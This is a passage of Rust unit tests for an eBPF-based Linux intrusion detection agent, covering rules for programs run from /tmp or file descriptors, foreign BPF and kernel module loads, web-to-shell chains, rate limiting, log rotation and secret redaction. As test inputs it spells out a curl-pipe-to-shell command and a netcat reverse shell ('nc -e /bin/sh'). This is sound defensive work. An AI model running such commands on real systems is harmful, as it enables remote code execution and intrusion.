        assert_eq!(s.n["rule_exec_from_temp"], 1);
        assert_eq!(s.n["rule_exec_from_fd"], 2);
        assert_eq!(s.n["exec_fd_runtime"], 1);
        assert_eq!(s.n["exec"], 5);
    }

    /// M6: a program called `tyrosecd` from /tmp is a finding; the agent's own helper and program file are not
    #[test]
    fn a_program_that_only_calls_itself_tyrosecd_is_reported() {
        let (mut s, _d) = h();
        s.own_exe = "/usr/local/sbin/tyrosecd".into();
        s.on_event(&p(exec(200, NOPID, "tyrosecd", "/tmp/tyrosecd", &["tyrosecd"])));
        assert_eq!(s.n["rule_exec_from_temp"], 1, "comm is chosen by the one who starts the program");
        // the helper's children (self test) and the agent's own file are not findings
        s.set_self(300);
        s.on_event(&p(exec(301, 300, "tyrosd-selftest", "/tmp/x/tyrosecd", &["x"])));
        s.own_exe = "/tmp/lab/tyrosecd".into();
        s.on_event(&p(exec(302, NOPID, "tyrosecd", "/tmp/lab/tyrosecd", &["tyrosecd"])));
        assert_eq!(s.n["rule_exec_from_temp"], 1);
    }

    /// M6: exceptions hold for the program file, not for the name
    #[test]
    fn exceptions_need_a_system_program_file_with_a_matching_name() {
        let (mut s, _d) = h();
        // BPF: a process that calls itself `systemd`
        s.remember_exe(10, "/tmp/systemd".into());
        s.remember_exe(11, "/usr/lib/systemd/systemd".into());
        s.remember_exe(12, "/home/eve/systemd".into());
        s.on_event(&p(sys(EV_BPF, 10, "systemd", 5, "")));
        s.on_event(&p(sys(EV_BPF, 12, "systemd", 5, "")));
        s.on_event(&p(sys(EV_BPF, NOPID, "systemd", 5, ""))); // program file unknown: not trusted
        assert_eq!((s.n["rule_bpf_load_foreign"], s.n.get("bpf_ok").copied().unwrap_or(0)), (3, 0));
        s.on_event(&p(sys(EV_BPF, 11, "systemd", 5, "")));
        assert_eq!(s.n["bpf_ok"], 1);
        // an empty name (prctl) is no exception any more
        s.on_event(&p(sys(EV_BPF, 13, "", 5, "")));
        assert_eq!(s.n["rule_bpf_load_foreign"], 4);
        // modules: modprobe from the home folder
        s.remember_exe(20, "/home/eve/modprobe".into());
        s.remember_exe(21, "/usr/sbin/modprobe".into());
        s.on_event(&p(sys(EV_MODULE, 20, "modprobe", 1, "")));
        s.on_event(&p(sys(EV_MODULE, 21, "modprobe", 1, "")));
        assert_eq!((s.n["rule_kmod_load"], s.n["module_ok"]), (1, 1));
        // memfd: right folder but a different program name
        s.remember_exe(30, "/usr/bin/evil".into());
        s.remember_exe(31, "/usr/lib/chromium/chrome".into());
        s.on_event(&p(sys(EV_MEMFD, 30, "chrome", 0, "x")));
        s.on_event(&p(sys(EV_MEMFD, 31, "chrome", 0, "x")));
        assert_eq!((s.n["rule_memfd_create"], s.n["memfd_ok"]), (1, 1));
        // the hit names the program file
        assert!(s.hits.iter().any(|h| h.rule == "memfd_create" && h.detail.contains("exe=/usr/bin/evil")));
    }

    /// F6: below /opt and /snap the program file only counts when it and its folders belong to root and nobody else may write
    #[test]
    fn opt_and_snap_are_trusted_only_for_root_owned_unwritable_files() {
        // the file system check as a parameter: a service user's folder, a root folder
        assert!(!trusted_exe_with("/opt/app/chrome", "chrome", "", &|_| false));
        assert!(trusted_exe_with("/opt/google/chrome/chrome", "chrome", "", &|_| true));
        assert!(!trusted_exe_with("/snap/x/y/chrome", "other", "", &|_| true), "the name must fit too");
        // /usr stays trusted without a check (a folder only root can write to)
        assert!(trusted_exe_with("/usr/bin/runc", "runc", "", &|_| false));
        // the real check on a real tree: owned by someone else (a test user) or writable -> no
        let d = tempfile::tempdir().unwrap();
        let f = d.path().join("prog");
        std::fs::write(&f, b"x").unwrap();
        assert!(!root_only_below(f.to_str().unwrap()) || unsafe { libc::geteuid() } == 0);
        assert!(!root_only_below("/opt/does/not/exist"), "gone proves nothing");
        if unsafe { libc::geteuid() } == 0 {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(d.path(), std::fs::Permissions::from_mode(0o755)).unwrap();
            std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o755)).unwrap();
            // the top folder (here /tmp, in real use /opt) is not judged, everything below it is
            assert!(root_only_below(f.to_str().unwrap()));
            std::fs::set_permissions(d.path(), std::fs::Permissions::from_mode(0o775)).unwrap();
            assert!(!root_only_below(f.to_str().unwrap()), "a folder the group may write to");
            std::fs::set_permissions(d.path(), std::fs::Permissions::from_mode(0o755)).unwrap();
            std::fs::set_permissions(&f, std::fs::Permissions::from_mode(0o757)).unwrap();
            assert!(!root_only_below(f.to_str().unwrap()), "a file others may write to");
        }
        // /usr/bin/env: root owned, in a folder nobody else writes to (the walk stops at the root folder: `/usr` itself is checked)
        if unsafe { libc::geteuid() } == 0 || std::fs::metadata("/usr/bin/env").map(|m| std::os::unix::fs::MetadataExt::uid(&m) == 0).unwrap_or(false) {
            assert!(root_only_below("/usr/bin/env"));
        }
    }

    /// M6: the parent exception for descriptor starts was `starts_with("exe")` / `("systemd")`
    #[test]
    fn descriptor_start_parent_exceptions_are_exact() {
        let (mut s, _d) = h();
        let (p40, p41, p42) = (NOPID - 40, NOPID - 41, NOPID - 42);
        s.remember_exe_uid(p40, "/usr/lib/systemd/systemd".into(), Some(0));
        s.remember_exe_uid(p41, "/tmp/runc".into(), Some(0));
        s.remember_exe_uid(p42, "/memfd:runc_cloned:/proc/self/exe (deleted)".into(), Some(0));
        let cases: [(u32, &str, bool); 7] = [
            (p40, "systemd", true),
            (NOPID, "systemd-x", false), // was accepted by starts_with("systemd")
            (NOPID, "execfoo", false),   // was accepted by starts_with("exe")
            (p41, "runc", false),        // right name, program in /tmp
            (p42, "exe", true),          // the re-executed runc
            (NOPID, "runc", true),       // unreadable parent: only for root (the test events have uid 0)
            (NOPID, "bash", false),
        ];
        for (i, (ppid, pcomm, ok)) in cases.iter().enumerate() {
            let before = s.n.get("exec_fd_runtime").copied().unwrap_or(0);
            s.on_event(&p(exec_p(500 + i as u32, *ppid, "x", pcomm, "/proc/self/fd/3", &["a"])));
            let after = s.n.get("exec_fd_runtime").copied().unwrap_or(0);
            assert_eq!(after > before, *ok, "parent {pcomm} (pid {ppid})");
        }
    }

    /// F1: `execve("/proc/self/exe")` makes comm "exe" and the program file "/proc/self/exe": a claim of the process, no proof
    #[test]
    fn a_program_that_executes_proc_self_exe_is_no_container_runtime() {
        let (mut s, _d) = h();
        let (att, att2, att3, runc_u) = (NOPID - 50, NOPID - 51, NOPID - 52, NOPID - 53);
        // the attacker (any user) started itself through /proc/self/exe; its child starts through a descriptor
        s.remember_exe_uid(att, "/proc/self/exe".into(), Some(1000));
        s.remember_exe_uid(att2, "/proc/4242/exe".into(), Some(0)); // even as "root": the name is no proof
        s.remember_exe_uid(att3, "/memfd:runc_cloned:/proc/self/exe (deleted)".into(), Some(1000)); // fake runc memfd, not root
        s.remember_exe_uid(runc_u, "/usr/bin/runc".into(), Some(1000)); // system file but not root
        for (i, pp) in [att, att2, att3, runc_u].iter().enumerate() {
            let mut ev = exec_p(600 + i as u32, *pp, "x", "exe", "/proc/self/fd/9", &["a"]);
            ev[24..28].copy_from_slice(&1000u32.to_ne_bytes()); // the child is no root either
            s.on_event(&p(ev));
        }
        assert_eq!(s.n.get("exec_fd_runtime").copied().unwrap_or(0), 0, "{:?}", s.n);
        assert_eq!(s.n["rule_exec_from_fd"], 4);
        // the real thing: root runc (system file) and its re-executed memfd form
        let (r1, r2) = (NOPID - 54, NOPID - 55);
        s.remember_exe_uid(r1, "/usr/bin/runc".into(), Some(0));
        s.remember_exe_uid(r2, "/memfd:runc_cloned:/proc/self/exe (deleted)".into(), Some(0));
        s.on_event(&p(exec_p(700, r1, "x", "runc", "/proc/self/fd/9", &["a"])));
        s.on_event(&p(exec_p(701, r2, "x", "exe", "/proc/self/fd/9", &["a"])));
        assert_eq!(s.n["exec_fd_runtime"], 2);
    }

    #[test]
    fn a_foreign_mount_namespace_is_no_system_file() {
        // the own process is in init's namespace when the test runs on the host; an unreadable pid is no difference
        assert!(!mount_ns_differs(NOPID));
        assert!(!mount_ns_differs(std::process::id()) || std::fs::read_link("/proc/1/ns/mnt").is_ok());
    }

    /// F2: noise of one rule does not push a rare rule out of the log; a refused hit leaves the gate (and its count) alone
    #[test]
    fn a_rare_rule_is_not_displaced_by_noise_of_another() {
        let (mut s, d) = h();
        for i in 0..40 {
            s.on_event(&p(exec(7, NOPID, "x", &format!("/tmp/noise{i}"), &["f"])));
        }
        assert!(s.n["hits_rate_limited"] >= 9, "{:?}", s.n);
        s.on_event(&p(sys(EV_BPF, NOPID - 60, "evilbpf", 5, "")));
        s.on_event(&p(sys(EV_MODULE, NOPID - 61, "evilmod", 1, "")));
        assert_eq!((s.n["rule_bpf_load_foreign"], s.n["rule_kmod_load"]), (1, 1));
        let lines = log_lines(&d);
        assert!(lines.iter().any(|l| l.contains("\"rule\":\"bpf_load_foreign\"")), "{lines:?}");
        assert!(lines.iter().any(|l| l.contains("\"rule\":\"kmod_load\"")));
        assert!(s.hits.iter().any(|h| h.rule == "bpf_load_foreign"));
        // many more noise hits do not push the rare one out of the in-memory list either
        for i in 0..200 {
            for b in s.buckets.values_mut() {
                b.last -= Duration::from_secs(3);
            }
            s.on_event(&p(exec(7, NOPID, "x", &format!("/tmp/more{i}"), &["f"])));
        }
        assert!(s.hits.iter().any(|h| h.rule == "bpf_load_foreign"));
        assert!(s.hits.len() <= MAX_HITS);
    }

    #[test]
    fn a_refused_hit_does_not_create_a_gate_or_lose_the_repeat_count() {
        let (mut s, d) = h();
        s.on_event(&p(exec(7, NOPID, "x", "/tmp/loop", &["loop"])));
        for _ in 0..5 {
            s.on_event(&p(exec(7, NOPID, "x", "/tmp/loop", &["loop"])));
        }
        // gate time over, bucket empty: the hit is refused, the count (5) stays in the old gate
        for g in s.gates.values_mut() {
            g.first -= Duration::from_secs(GATE_S + 1);
        }
        s.buckets.get_mut("exec_from_temp").unwrap().tokens = 0.0;
        s.on_event(&p(exec(7, NOPID, "x", "/tmp/loop", &["loop"])));
        assert_eq!(s.gates.len(), 1);
        assert_eq!(s.gates.values().next().unwrap().suppressed, 5);
        // a refused NEW hit creates no gate
        s.on_event(&p(exec(7, NOPID, "x", "/tmp/other", &["loop"])));
        assert_eq!(s.gates.len(), 1);
        // tokens back: the next line carries the count
        for b in s.buckets.values_mut() {
            b.last -= Duration::from_secs(120);
        }
        s.on_event(&p(exec(7, NOPID, "x", "/tmp/loop", &["loop"])));
        assert!(log_lines(&d).last().unwrap().contains("+5 identical"), "{:?}", log_lines(&d));
    }

    #[test]
    fn web_chain_needs_a_web_parent() {
        let (mut s, _d) = h();
        // the parent comm comes from the kernel event itself (works for parents that have already exited)
        s.on_event(&p(exec_p(4001, 4000, "sh", "php-fpm8.2", "/bin/sh", &["sh", "-c", "curl http://x/y|sh"])));
        assert_eq!(s.n["rule_web_spawns_tool"], 1);
        s.on_event(&p(exec_p(4101, 4100, "curl", "bash", "/usr/bin/curl", &["curl", "x"])));
        assert_eq!(s.n.get("rule_web_spawns_tool").copied().unwrap_or(0), 1);
        // an event without the parent name falls back to the process table
        tyrosd_core::proctable::insert(Entry { pid: 4200, ppid: 1, comm: "nginx".into(), ..Default::default() });
        s.on_event(&p(exec(4201, 4200, "nc", "/usr/bin/nc", &["nc", "-e", "/bin/sh", "x", "4444"])));
        assert_eq!(s.n["rule_web_spawns_tool"], 2);
        let hit = s.hits.back().unwrap();
        assert!(hit.detail.contains("prog=nc") && hit.rule == "web_spawns_tool");
    }

    #[test]
    fn chain_from_web_request_to_shell_to_connection_is_logged_once() {
        let _g = crate::CHAIN_TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let (mut s, d) = h();
        tyrosd_core::chain::set_enabled(false); // clears the correlator: a program of another test must not wait for this request line
        tyrosd_core::chain::drain(); // the outbox is global: leftovers of other tests must not count here
        tyrosd_core::chain::set_enabled(true);
        tyrosd_core::chain::note_web(now_ms(), now_ms(), "203.0.113.7", "POST", "/up/x.php", 200, 12);
        s.on_event(&p(exec_p(8001, 8000, "sh", "php-fpm8.2", "/bin/sh", &["sh", "-c", "curl http://x/y|sh"])));
        s.on_event(&p(net(EV_NET, 8001, "curl", false, [198, 51, 100, 5], 443)));
        s.tick();
        tyrosd_core::chain::set_enabled(false);
        // the correlator and its outbox are global and other tests of this binary run at the same time (a program under php-fpm of
        // another test can wait for a request line too): only the chain of THIS test (pid 8001) is judged
        assert!(s.n["chain_incident"] >= 1);
        let log = std::fs::read_to_string(d.path().join("ebpf-shadow.jsonl")).unwrap();
        // first report with web+exec, one more when the connection joined; nothing with private addresses
        let mine: Vec<&str> = log.lines().filter(|l| l.contains("\"rule\":\"ebpf_chain\"") && l.contains("\"pid\":8001")).collect();
        assert!(!mine.is_empty() && mine.len() <= 2, "{mine:?}");
        assert!(log.contains("web:POST /up/x.php"));
        assert!(log.contains("198.51.100.5:443/tcp"));
    }

    #[test]
    fn module_bpf_memfd_allow_lists() {
        let (mut s, _d) = h();
        s.remember_exe(6, "/usr/lib/systemd/systemd-udevd".into());
        s.remember_exe(9, "/usr/bin/cilium-agent".into());
        s.remember_exe(12, "/usr/bin/chrome".into());
        s.on_event(&p(sys(EV_MODULE, 5, "insmod", 1, "")));
        s.on_event(&p(sys(EV_MODULE, 6, "systemd-udevd", 1, "")));
        s.on_event(&p(sys(EV_MODULE, 7, "rmmod", 2, "x")));
        assert_eq!((s.n["rule_kmod_load"], s.n["module_ok"], s.n["module_unload"]), (1, 1, 1));
        s.on_event(&p(sys(EV_BPF, 8, "evilbpf", 5, "")));
        s.on_event(&p(sys(EV_BPF, 9, "cilium-agent", 5, "")));
        s.on_event(&p(sys(EV_BPF, 10, "evilbpf", 0, ""))); // map create alone is not reported
        assert_eq!((s.n["rule_bpf_load_foreign"], s.n["bpf_ok"]), (1, 1));
        s.on_event(&p(sys(EV_MEMFD, 11, "php", 0, "payload")));
        s.on_event(&p(sys(EV_MEMFD, 12, "chrome", 0, "x")));
        assert_eq!((s.n["rule_memfd_create"], s.n["memfd_ok"]), (1, 1));
    }

    #[test]
    fn shadow_log_is_bounded_and_secrets_are_redacted() {
        let (mut s, d) = h();
        s.on_event(&p(exec(1, 2, "x", "/tmp/a", &["a", "--password=hunter2hunter2", "AWS_SECRET_ACCESS_KEY=abcdefghijklmnopqrstuvwxyz0123456789ABCD"])));
        let h0 = s.hits.back().unwrap();
        assert!(!h0.detail.contains("hunter2hunter2"));
        // the log file exists and does not grow without limit
        for i in 0..8000 {
            s.on_event(&p(exec(1, 2, "x", &format!("/tmp/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa{i}"), &["a"])));
        }
        let size = std::fs::metadata(d.path().join("ebpf-shadow.jsonl")).unwrap().len();
        assert!(size <= LOG_MAX + 1024, "{size}");
        assert!(s.hits.len() <= MAX_HITS);
    }

    fn log_lines(d: &tempfile::TempDir) -> Vec<String> {
        std::fs::read_to_string(d.path().join("ebpf-shadow.jsonl")).map(|t| t.lines().map(String::from).collect()).unwrap_or_default()
    }

    /// M4: 20 000 identical hits cost one log line (plus a counter); the first evidence stays
    #[test]
    fn identical_hits_are_aggregated() {
        let (mut s, d) = h();
        for _ in 0..20_000 {
            s.on_event(&p(exec(7, NOPID, "x", "/tmp/loop", &["loop"])));
        }
        assert_eq!(s.n["rule_exec_from_temp"], 20_000, "every hit is counted");
        assert_eq!(s.n["hits_aggregated"], 19_999);
        let lines = log_lines(&d);
        assert_eq!(lines.len(), 1, "{lines:?}");
        assert!(lines[0].contains("/tmp/loop"));
        // after the gate time the next line carries the number that was only counted
        for g in s.gates.values_mut() {
            g.first -= Duration::from_secs(GATE_S + 1);
        }
        s.on_event(&p(exec(7, NOPID, "x", "/tmp/loop", &["loop"])));
        let lines = log_lines(&d);
        assert_eq!(lines.len(), 2);
        assert!(lines[1].contains("+19999 identical"), "{}", lines[1]);
    }

    /// M4: a flood of DIFFERENT hits is limited globally; a summary line says how many were left out
    #[test]
    fn a_flood_of_different_hits_is_limited_in_lines_and_cost() {
        let (mut s, d) = h();
        let t0 = Instant::now();
        for i in 0..5000 {
            s.on_event(&p(exec(7, NOPID, "x", &format!("/tmp/f{i}"), &["f"])));
        }
        assert_eq!(s.n["rule_exec_from_temp"], 5000);
        assert!(s.n["hits_rate_limited"] >= 4000, "{:?}", s.n);
        let lines = log_lines(&d);
        assert!(lines.len() <= 40, "{} lines", lines.len());
        assert!(lines[0].contains("/tmp/f0"), "the first evidence is kept");
        assert!(t0.elapsed() < Duration::from_secs(5), "{:?}", t0.elapsed());
        // the tokens come back with time; the next line says how much was left out
        for b in s.buckets.values_mut() {
            b.last -= Duration::from_secs(120);
        }
        s.on_event(&p(exec(7, NOPID, "x", "/tmp/after", &["f"])));
        let lines = log_lines(&d);
        assert!(lines.iter().any(|l| l.contains("\"rule\":\"suppressed\"") && l.contains("not logged")), "{}", lines.last().unwrap());
        assert!(lines.last().unwrap().contains("/tmp/after"));
    }

    /// M4: rotation keeps three older files (not one), so a flood does not wipe the evidence; the total stays bounded
    #[test]
    fn rotation_keeps_older_files_and_stays_bounded() {
        let (mut s, d) = h();
        s.log_max = 1500;
        for i in 0..200 {
            for b in s.buckets.values_mut() {
                b.last -= Duration::from_secs(5); // keeps the line limit out of the way
            }
            s.on_event(&p(exec(7, NOPID, "x", &format!("/tmp/evidence-{i:04}"), &["f"])));
        }
        let names: Vec<String> = std::fs::read_dir(d.path()).unwrap().map(|e| e.unwrap().file_name().to_string_lossy().into_owned()).collect();
        for want in ["ebpf-shadow.jsonl", "ebpf-shadow.jsonl.1", "ebpf-shadow.jsonl.2", "ebpf-shadow.jsonl.3"] {
            assert!(names.iter().any(|n| n == want), "{want} missing in {names:?}");
        }
        assert!(!names.iter().any(|n| n == "ebpf-shadow.jsonl.4"), "{names:?}");
        let total: u64 = names.iter().map(|n| std::fs::metadata(d.path().join(n)).unwrap().len()).sum();
        assert!(total <= 4 * (1500 + 600), "{total}");
        // owner only
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(std::fs::metadata(d.path().join("ebpf-shadow.jsonl")).unwrap().permissions().mode() & 0o777, 0o600);
    }

    /// L8: when the log cannot be rotated it is not written (bounded beats complete) and the agent goes on
    #[test]
    fn a_log_that_cannot_be_rotated_is_left_alone() {
        let d = tempfile::tempdir().unwrap();
        let mut s = Handler::new("/nonexistent/folder/for/the/log", None);
        s.log_max = 100;
        s.log_bytes = 1000; // as if the file were big
        for i in 0..5 {
            s.on_event(&p(exec(7, NOPID, "x", &format!("/tmp/z{i}"), &["f"])));
        }
        assert!(s.n["log_dropped"] >= 5, "{:?}", s.n);
        assert!(s.log_blocked.is_some());
        drop(d);
    }

    /// L8: no writing through a symbolic link
    #[test]
    fn the_log_is_not_written_through_a_symbolic_link() {
        let (mut s, d) = h();
        let target = d.path().join("elsewhere");
        std::fs::write(&target, "keep").unwrap();
        std::os::unix::fs::symlink(&target, d.path().join("ebpf-shadow.jsonl")).unwrap();
        s.on_event(&p(exec(7, NOPID, "x", "/tmp/sym", &["f"])));
        assert_eq!(std::fs::read_to_string(&target).unwrap(), "keep");
    }

    /// F3: the one who starts the flood is named when the sensors pause
    #[test]
    fn the_cause_of_a_pause_is_named() {
        let (mut s, d) = h();
        for i in 0..300u32 {
            let mut e = exec_p(9000 + i, 1, "forker", "bash", "/usr/bin/true", &["true"]);
            e[24..28].copy_from_slice(&1234u32.to_ne_bytes());
            s.on_event(&p(e));
        }
        for i in 0..5u32 {
            s.on_event(&p(exec_p(9500 + i, 1, "cron", "systemd", "/usr/bin/true", &["true"])));
        }
        let top = s.note_pause("cpu:9.0%");
        assert_eq!((top[0].uid, top[0].comm.as_str(), top[0].parent.as_str(), top[0].execs), (1234, "forker", "bash", 300));
        let log = log_lines(&d);
        assert!(log.last().unwrap().contains("sensor_pause") && log.last().unwrap().contains("uid=1234 comm=forker parent=bash execs=300"), "{log:?}");
        // the minute counters rotate and stay bounded
        for i in 0..2000u32 {
            s.on_event(&p(exec_p(1, 1, &format!("c{i}"), "bash", "/usr/bin/true", &["true"])));
        }
        assert!(s.src_cur.len() <= MAX_SRC);
    }

    #[test]
    fn flows_are_aggregated_and_capped() {
        let (mut s, _d) = h();
        for _ in 0..3 {
            s.on_event(&p(net(EV_NET, 7, "nginx", false, [203, 0, 113, 34], 443)));
        }
        s.on_event(&p(net(EV_UDP, 7, "nginx", false, [8, 8, 4, 4], 9999)));
        assert_eq!(s.flow_count(), 2);
        assert_eq!(s.flows_top(1)[0].count, 3);
        assert_eq!(s.n["rule_udp_web_egress"], 1);
        for i in 0..3000u32 {
            s.on_event(&p(net(EV_NET, 7, "x", false, [10, (i >> 8) as u8, i as u8, 1], 80)));
        }
        assert!(s.flow_count() <= MAX_FLOWS);
    }

    #[test]
    fn connect_comparison_with_the_snapshot() {
        // `tick` empties the global chain outbox: it must not run while the chain test waits for its chain
        let _g = crate::CHAIN_TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        let d = tempfile::tempdir().unwrap();
        let snap: Snapshot = Box::new(|| vec![("203.0.113.34".to_string(), 443)]);
        let mut s = Handler::new(d.path().to_str().unwrap(), Some(snap));
        s.on_event(&p(net(EV_NET, 7, "curl", false, [203, 0, 113, 34], 443)));
        s.on_event(&p(net(EV_NET, 7, "curl", false, [1, 2, 3, 4], 8080)));
        for (_, _, t) in s.pending.iter_mut() {
            *t -= Duration::from_secs(40);
        }
        s.last_snap -= Duration::from_secs(20);
        // the snapshot is taken now: both connects are older than it -> the first is in it only if the snapshot is newer
        s.tick();
        assert_eq!(s.n.get("connect_in_snapshot").copied().unwrap_or(0) + s.n.get("connect_kernel_only").copied().unwrap_or(0), 2);
        assert_eq!(s.n.get("connect_kernel_only").copied().unwrap_or(0), 1, "the 1.2.3.4 connect is not in the snapshot");
    }
}
